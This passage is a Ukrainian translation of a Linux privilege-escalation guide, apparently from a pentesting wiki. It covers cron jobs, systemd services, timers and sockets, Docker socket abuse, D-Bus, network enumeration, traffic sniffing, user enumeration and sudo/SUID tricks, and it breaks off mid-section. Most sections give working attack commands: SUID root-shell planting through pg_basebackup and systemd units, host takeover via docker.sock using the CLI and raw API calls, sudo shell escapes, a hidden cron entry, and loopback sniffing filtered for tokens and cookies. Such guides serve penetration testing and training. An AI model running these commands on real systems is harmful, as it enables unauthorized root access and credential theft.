Успішну заміну підписали за допомогою ELF-підписувача, використавши витеклі закриті ключі для підпису. У [документації формату](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) описано секцію підпису, сформовану на основі `.text` виконуваного файлу. Не показано, що простого додавання сертифіката або відповідного рядка до `.text_sig` достатньо для проходження невидимої перевірки. Перш ніж робити висновок, що бінарний файл із підписом, доступний для запису, можна використати для атаки, перевірте фактичний шлях завдання за розкладом, ефективний доступ на запис, запуск від імені root і політику перевірки. Секція `.text_sig` сама по собі є лише підказкою для перевірки.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Часті завдання cron

Можна відстежувати процеси, щоб знаходити ті, що запускаються кожні 1, 2 або 5 хвилин. Можливо, вам удасться цим скористатися й підвищити привілеї.

Наприклад, щоб **відстежувати процеси кожні 0,1 с протягом 1 хвилини**, **відсортувати за кількістю запусків від найменшої** і видалити команди, які запускалися найчастіше, виконайте:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Також можна скористатися** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (ця утиліта відстежуватиме й показуватиме кожен запущений процес).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Резервні копії від root, які зберігають біти режиму, встановлені зловмисником (pg_basebackup)

Якщо cron-завдання, запущене від root, викликає `pg_basebackup` (або будь-яке рекурсивне копіювання) для каталогу бази даних, до якого ви маєте доступ на запис, ви можете підкласти **бінарний файл SUID/SGID** , який буде скопійовано повторно як **root:root** із тими самими бітами режиму до каталогу резервних копій.<sup>[[26]](#references)</sup>

Типовий порядок виявлення (від імені користувача БД із низькими привілеями):
- Скористайтеся `pspy`, щоб виявити cron-завдання root, яке щохвилини викликає щось на кшталт `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`.
- Переконайтеся, що вихідний кластер (наприклад, `/var/lib/postgresql/14/main`) доступний вам для запису, а каталог призначення (`/opt/backups/current`) після виконання завдання належить root.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Це працює, оскільки `pg_basebackup` зберігає біти режиму файлів під час копіювання кластера; коли команду запускає root, файли призначення успадковують **власника root і вибрані зловмисником біти SUID/SGID**. Будь-яка подібна привілейована процедура резервного копіювання/копіювання, яка зберігає дозволи й записує файли до місця, звідки їх можна виконати, є вразливою.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Невидимі cron-завдання

Можна створити завдання cron, **додавши символ повернення каретки після коментаря** (без символу нового рядка), і воно працюватиме. Приклад (зверніть увагу на символ повернення каретки):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Щоб виявити такі приховані записи, перевіряйте файли cron за допомогою інструментів, які показують керівні символи:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Служби

### <span class="translation-source-anchor" id="writable-service-files"></span>Файли _.service_ , доступні для запису

Перевірте, чи можете ви записувати до будь-якого файлу `.service`; якщо так, ви **можете змінити його** , щоб він **виконував** ваш **бекдор, коли службу** **запускають**, **перезапускають** або **зупиняють** (можливо, доведеться дочекатися перезавантаження машини).\
Наприклад, створіть бекдор у файлі .service за допомогою **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Бінарні файли служб, доступні для запису

Пам’ятайте: якщо у вас є **дозвіл на запис до бінарних файлів, які виконуються службами**, ви можете замінити їх бекдорами, щоб під час повторного запуску служб виконувалися бекдори.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH у systemd — відносні шляхи

Переглянути PATH, який використовує **systemd** , можна за допомогою:

```bash
systemctl show-environment
```

Якщо ви виявите, що можете **записувати** до будь-якого каталогу в цьому шляху, можливо, ви зможете **підвищити привілеї**. Пошукайте **відносні шляхи, що використовуються у файлах конфігурації служб** , наприклад:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Потім створіть **виконуваний файл** із **тим самим ім’ям, що й бінарний файл у відносному шляху** , у доступному для запису каталозі з PATH systemd. Коли службі накажуть виконати вразливу дію (**запуск**, **зупинку**, **перезавантаження**), буде виконано ваш **бекдор** (користувачі без привілеїв зазвичай не можуть запускати чи зупиняти служби, але перевірте, чи можете скористатися `sudo -l`).

**Докладніше про служби читайте в `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Таймери**

**Таймери** — це файли модулів systemd, назви яких закінчуються на `**.timer**` і які керують файлами `**.service**` або подіями. **Таймери** можна використовувати як альтернативу cron: вони мають вбудовану підтримку подій календарного часу й монотонного часу та можуть виконуватися асинхронно.

Перелічити всі таймери можна так:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Таймери, доступні для запису

Якщо ви можете змінювати таймер, то можете змусити його запускати певні об’єкти systemd.unit (наприклад, `.service` або `.target`)

```bash
Unit=backdoor.service
```

У документації можна прочитати, що таке Unit:

> Модуль, який активується після спрацювання цього таймера. Аргументом є назва модуля, суфікс якої не дорівнює «.timer». Якщо значення не вказано, за замовчуванням використовується служба з такою самою назвою, як у модуля таймера, але без суфікса. (Див. вище.) Рекомендується, щоб назви модуля, який активується, і модуля таймера були однаковими, за винятком суфікса.

Отже, щоб скористатися цим дозволом, потрібно:

- Знайти модуль systemd (наприклад, `.service`), який **запускає бінарний файл, доступний для запису**
- Знайти модуль systemd, який **запускає відносний шлях** , і мати **права на запис** до **PATH systemd** (щоб підмінити цей виконуваний файл)

**Докладніше про таймери: `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Увімкнення таймера**

Щоб увімкнути таймер, потрібні права root і необхідно виконати:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Зауважте, що **таймер** **активується** створенням символічного посилання на нього в `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Сокети

Сокети домену Unix (UDS) забезпечують **взаємодію процесів** на тих самих або різних машинах у клієнт-серверних моделях. Для міжкомп’ютерної взаємодії вони використовують стандартні файли дескрипторів Unix і налаштовуються за допомогою файлів `.socket`.<sup>[[14]](#references)</sup>

Сокети можна налаштувати за допомогою файлів `.socket`.

**Докладніше про сокети: `man systemd.socket`.** У цьому файлі можна налаштувати кілька цікавих параметрів:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Ці параметри відрізняються, але їх об’єднує те, що вони **вказують, де сокет очікуватиме на з’єднання** (шлях до файла сокета AF_UNIX, адреса IPv4/6 та/або номер порту для прослуховування тощо).
- `Accept`: приймає логічне значення. Якщо **так**, для кожного вхідного з’єднання **створюється окремий екземпляр служби** , якому передається лише сокет з’єднання. Якщо **ні**, усі сокети, що очікують на з’єднання, **передаються запущеному модулю служби**, і для всіх з’єднань створюється лише один модуль служби. Це значення ігнорується для датаграмних сокетів і FIFO, де один модуль служби безумовно обробляє весь вхідний трафік. **За замовчуванням — false**. З міркувань продуктивності нові служби рекомендується писати лише так, щоб вони працювали з `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: приймають один або кілька командних рядків, які **виконуються до** або **після** того, як **сокети**/FIFO для прослуховування буде **створено** та прив’язано відповідно. Першим токеном командного рядка має бути абсолютне ім’я файлу, за яким ідуть аргументи для процесу.
- `ExecStopPre`, `ExecStopPost`: Додаткові **команди** , які **виконуються до** або **після** того, як прослуховувані **сокети**/FIFO буде **закрито** й видалено відповідно.
- `Service`: Визначає назву модуля **служби** , яку потрібно **активувати** у разі **вхідного трафіку**. Це налаштування дозволено лише для сокетів із Accept=no. Типово використовується служба з такою самою назвою, як і сокет (із заміненим суфіксом). У більшості випадків цю опцію використовувати не потрібно.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Файли .socket із правом запису

Якщо ви знайшли файл `.socket`, **доступний для запису** , можете **додати** на початку розділу `[Socket]` щось на кшталт: `ExecStartPre=/home/kali/sys/backdoor`, і бекдор виконуватиметься перед створенням сокета. Тому вам, **імовірно, доведеться зачекати, доки машину перезавантажать.**\
_Зверніть увагу: система має використовувати конфігурацію цього файла сокета, інакше бекдор не буде виконано_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Активація сокета + доступний для запису шлях до модуля (створення відсутньої служби)

Ще одне небезпечне неправильне налаштування:

- модуль сокета з `Accept=no` і `Service=<name>.service`
- відсутній модуль служби, на який є посилання
- зловмисник може записувати в `/etc/systemd/system` (або інший шлях пошуку модулів)

У такому разі зловмисник може створити `<name>.service`, а потім спрямувати трафік до сокета, щоб systemd завантажив і запустив нову службу з правами root.

Короткий алгоритм:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Сокети, доступні для запису

Якщо ви **виявили сокет, доступний для запису** (_тут ідеться про Unix-сокети, а не про конфігураційні файли `.socket`_), тоді **ви можете обмінюватися даними** з цим сокетом і, можливо, скористатися вразливістю.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Перелік Unix-сокетів

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Пряме підключення

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Приклад експлуатації:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP-сокети

Зверніть увагу, що можуть бути **сокети, які очікують на HTTP** -запити (_йдеться не про файли .socket, а про файли, що виконують роль Unix-сокетів_). Перевірити це можна так:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Якщо сокет **відповідає на HTTP** -запит, ви можете **обмінюватися** з ним даними й, можливо, **скористатися вразливістю**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Сокет Docker, доступний для запису

Сокет Docker, який часто розташований за адресою `/var/run/docker.sock`, є критично важливим файлом, який потрібно захистити. За замовчуванням записувати в нього можуть користувач `root` і учасники групи `docker`. Можливість запису в цей сокет може призвести до підвищення привілеїв. Ось пояснення, як це можна зробити, а також альтернативні методи на випадок, якщо Docker CLI недоступний.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Підвищення привілеїв за допомогою Docker CLI**

Якщо у вас є доступ на запис до сокета Docker, ви можете підвищити привілеї за допомогою таких команд:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Ці команди дають змогу запустити контейнер із доступом рівня root до файлової системи хоста.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Безпосереднє використання Docker API**

Якщо Docker CLI недоступний, сокетом Docker усе ще можна зловживати, надсилаючи необроблені HTTP-запити через Unix-сокет. Найнадійніший порядок дій такий:

- створіть допоміжний контейнер із тривалим часом роботи та змонтуйте в нього кореневу файлову систему хоста
- запустіть його
- створіть екземпляр `exec` у цьому допоміжному контейнері
- запустіть екземпляр `exec` і отримайте вивід через API

**Перелік образів Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Створення та запуск допоміжного контейнера**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Створення екземпляра exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Запуск екземпляра exec і отримання виводу**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Цей спосіб зазвичай надійніший, ніж спроби вручну керувати `attach` за допомогою `socat` або `nc -U`. Створивши допоміжний контейнер із `/:/host`, ви можете використовувати додаткові екземпляри `exec`, щоб читати файли, наприклад `/host/root/...`, додавати ключі SSH у `/host/root/.ssh` або змінювати файли запуску хоста.

### <span class="translation-source-anchor" id="others"></span>Інші способи

Зауважте, що якщо ви маєте дозвіл на запис у сокет docker, оскільки **входите до групи `docker`** , у вас є [**більше способів підвищити привілеї**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Якщо [**API Docker прослуховує порт** , ви також можете скомпрометувати його](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Дізнайтеся про **інші способи вийти з контейнерів або зловживати середовищами виконання контейнерів для підвищення привілеїв** :


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Підвищення привілеїв у Containerd (ctr)

Якщо ви виявили, що можете використовувати команду **`ctr`** , прочитайте цю сторінку, оскільки **можливо, ви зможете зловживати нею для підвищення привілеїв**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Підвищення привілеїв у **RunC**

Якщо ви виявили, що можете виконати команду **`runc`** , прочитайте цю сторінку: **можливо, ви зможете скористатися нею для підвищення привілеїв**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus — це складна **система міжпроцесної взаємодії (IPC)** , яка дає змогу програмам ефективно взаємодіяти й обмінюватися даними. Розроблена з урахуванням сучасних систем Linux, вона пропонує надійну інфраструктуру для різних форм взаємодії між програмами.<sup>[[16]](#references)</sup>

Система є універсальною та підтримує базовий IPC, що полегшує обмін даними між процесами й нагадує **вдосконалені доменні сокети UNIX**. Крім того, вона допомагає транслювати події або сигнали, забезпечуючи безперебійну взаємодію компонентів системи. Наприклад, сигнал від служби Bluetooth про вхідний дзвінок може спонукати музичний програвач вимкнути звук, покращуючи взаємодію з користувачем. Крім того, D-Bus підтримує систему віддалених об’єктів, спрощуючи запити до служб і виклики методів між програмами та оптимізуючи процеси, які традиційно були складними.

D-Bus працює за **моделлю дозволу/заборони**, керуючи дозволами на повідомлення (виклики методів, надсилання сигналів тощо) на основі сукупної дії відповідних правил політик. Ці політики визначають взаємодію з шиною та потенційно можуть дозволити підвищення привілеїв через експлуатацію цих дозволів.

Нижче наведено приклад такої політики з `/etc/dbus-1/system.d/wpa_supplicant.conf`, де вказано дозволи для користувача root володіти об’єктом `fi.w1.wpa_supplicant1`, надсилати йому повідомлення та отримувати їх від нього.

Політики без зазначеного користувача чи групи застосовуються універсально, тоді як політики контексту «за замовчуванням» застосовуються до всіх випадків, на які не поширюються інші конкретні політики.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Дізнайтеся тут, як перелічити та експлуатувати канал зв’язку D-Bus:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Мережа**

Завжди цікаво дослідити мережу й з’ясувати місце машини в ній.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Загальне дослідження

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Якщо активний запис `/etc/inetd.conf` запускає GNU Inetutils `telnetd` від імені root, перевірте налаштовану версію виконуваного файла та локальний слухач, навіть якщо порт прив’язаний лише до петльового інтерфейсу. У версіях GNU Inetutils від 1.9.3 до 2.7 була [вразливість обходу автентифікації Telnet](https://seclists.org/oss-sec/2026/q1/89), через яку передане клієнтом значення `USER` потрапляло до `login -f` (CVE-2026-24061). Процес або рядок версії є лише ознакою; перш ніж вважати систему вразливою, перевірте наявність виправлення від постачальника та фактичний стан служби. Докладнішу інформацію наведено в [посібнику з Telnet](../../../network-services-pentesting/pentesting-telnet.md).

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Швидка первинна перевірка вихідної фільтрації

Якщо вузол може виконувати команди, але зворотні виклики не проходять, швидко перевірте фільтрацію DNS, транспорту, проксі та маршрутів:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Відкриті порти

Завжди перевіряйте мережеві служби, що працюють на машині, з якими ви не могли взаємодіяти до отримання доступу до неї:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Класифікуйте слухачі за адресою прив’язки:

- `0.0.0.0` / `[::]`: доступні на всіх локальних мережевих інтерфейсах.
- `127.0.0.1` / `::1`: лише локальні (хороші кандидати для тунелювання/переспрямування).
- Конкретні внутрішні IP-адреси (наприклад, `10.x`, `172.16/12`, `192.168.x`, `fe80::`): зазвичай доступні лише з внутрішніх сегментів.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Алгоритм перевірки локальних служб

Коли ви отримуєте контроль над хостом, служби, прив’язані до `127.0.0.1`, часто вперше стають доступними з вашої оболонки. Короткий алгоритм дій:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS як мережевий сканер (лише режим мережевого сканування)

Окрім локальних перевірок на підвищення привілеїв, linPEAS може працювати як спеціалізований мережевий сканер. Він використовує доступні двійкові файли з `$PATH` (зазвичай `fping`, `ping`, `nc`, `ncat`) і не встановлює інструменти.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Якщо передати `-d`, `-p` або `-i` без `-t`, linPEAS працюватиме як суто мережевий сканер (пропускаючи решту перевірок на підвищення привілеїв).

### <span class="translation-source-anchor" id="sniffing"></span>Перехоплення трафіку

Перевірте, чи можете ви перехоплювати трафік. Якщо так, можливо, вам вдасться отримати облікові дані.

```
timeout 1 tcpdump
```

Короткі практичні перевірки:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Loopback-інтерфейс (`lo`) особливо цінний після експлуатації, оскільки багато служб, доступних лише локально, передають через нього токени, файли cookie й облікові дані:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Записуйте зараз, аналізуйте пізніше:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Користувачі

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Загальне збирання інформації

Перевірте, **хто** ви, які у вас **привілеї** , які **користувачі** є в системі, хто може **увійти** в систему та хто має **привілеї root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Великий UID

У деяких версіях Linux була помилка, яка дозволяла користувачам із **UID > INT_MAX** підвищувати привілеї. Докладніше: [тут](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [тут](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) і [тут](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Скористайтеся експлойтом** : **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Групи

Перевірте, чи є ви **членом якоїсь групи** , що може надати вам привілеї root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Буфер обміну

Перевірте, чи є в буфері обміну щось цікаве (якщо це можливо)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Політика паролів

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Відомі паролі

Якщо ви **знаєте будь-який пароль** у середовищі, **спробуйте увійти під кожним користувачем** , використовуючи цей пароль.

### <span class="translation-source-anchor" id="su-brute"></span>Brute force через su

Якщо вас не турбує створення великого шуму, а на комп’ютері є двійкові файли `su` і `timeout`, можна спробувати підібрати пароль користувача за допомогою [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) з параметром `-a` також намагається підібрати паролі користувачів.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Зловживання доступом на запис до PATH

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Якщо ви виявите, що можете **записувати у якусь папку з $PATH** , можливо, ви зможете підвищити привілеї, **створивши бекдор у папці, доступній для запису** , і назвавши його ім’ям команди, яку буде виконано іншим користувачем (в ідеалі — root) і яка **не завантажується з папки, розташованої раніше** за вашу папку з доступом на запис у $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO та SUID

Можливо, вам дозволено виконувати певні команди за допомогою sudo або для них може бути встановлено біт suid. Перевірте це за допомогою:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Деякі **неочікувані команди дають змогу читати та/або записувати файли чи навіть виконувати команди**.<sup>[[8]](#references)</sup> Наприклад:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Конфігурація sudo може дозволяти користувачу виконувати певні команди з привілеями іншого користувача, не знаючи пароля.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

У цьому прикладі користувач `demo` може запускати `vim` від імені `root`; тепер отримати оболонку дуже просто: достатньо додати ключ SSH до каталогу root або викликати `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Незаключене в лапки порівняння Bash у скрипті sudo

У Bash права частина `[[ "$protected" == $candidate ]]` є шаблоном. Якщо скрипт sudo, що може запускатися від імені root, заповнює `candidate` з файлу, контрольованого тим, хто його викликає, значення на кшталт `prefix*` може збігтися з початком захищеного рядка. Різні шляхи успішного виконання та обробки помилок можуть у такому разі розкрити префікс через оракул. Візьміть праву частину в лапки (`[[ "$protected" == "$candidate" ]]`), якщо потрібна буквальна рівність. Перш ніж вважати незаключене в лапки порівняння експлуатованим, перевірте фактичні аргументи sudo, походження вхідних даних і спостережувану поведінку гілок виконання. У [посібнику GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) описано цю поведінку шаблонів.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Файли проєктів PrusaSlicer під sudo

Необмежене надання sudo з правами root для `prusaslicer` або `prusa-slicer` потребує перевірки, якщо користувач може вибирати проєкт `.3mf` для нарізання. Проєкт може містити скрипт постобробки, який запускається під час експорту G-коду; спеціально створені проєкти могли виконувати команди в PrusaSlicer аж до версії 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Перш ніж робити висновок про можливість перетину межі привілеїв, перевірте фактичне правило sudo, версію бінарного файла й виправлення від постачальника, джерело проєкту та те, чи виконується відповідний шлях експорту. Фіксований аргумент проєкту або чинна політика `NOEXEC` можуть змінити результат. Сам факт наявності встановленого слайсера не доводить існування шляху підвищення привілеїв.

### SETENV

Ця директива дає змогу користувачеві **встановлювати змінну середовища** під час виконання програми:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Цей приклад, **заснований на машині HTB Admirer**, був **вразливим** до **перехоплення PYTHONPATH** , що дозволяло завантажити довільну бібліотеку Python під час виконання скрипту з правами root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Отруєння доступного для запису `__pycache__` / `.pyc` в імпортах Python, дозволених через sudo

Якщо **скрипт Python, дозволений через sudo** , імпортує модуль із каталогу пакета, де **доступний для запису `__pycache__`**, можливо, ви зможете замінити кешований файл `.pyc` і під час наступного імпорту виконати код із правами привілейованого користувача.<sup>[[30]](#references)</sup>

- Чому це працює:
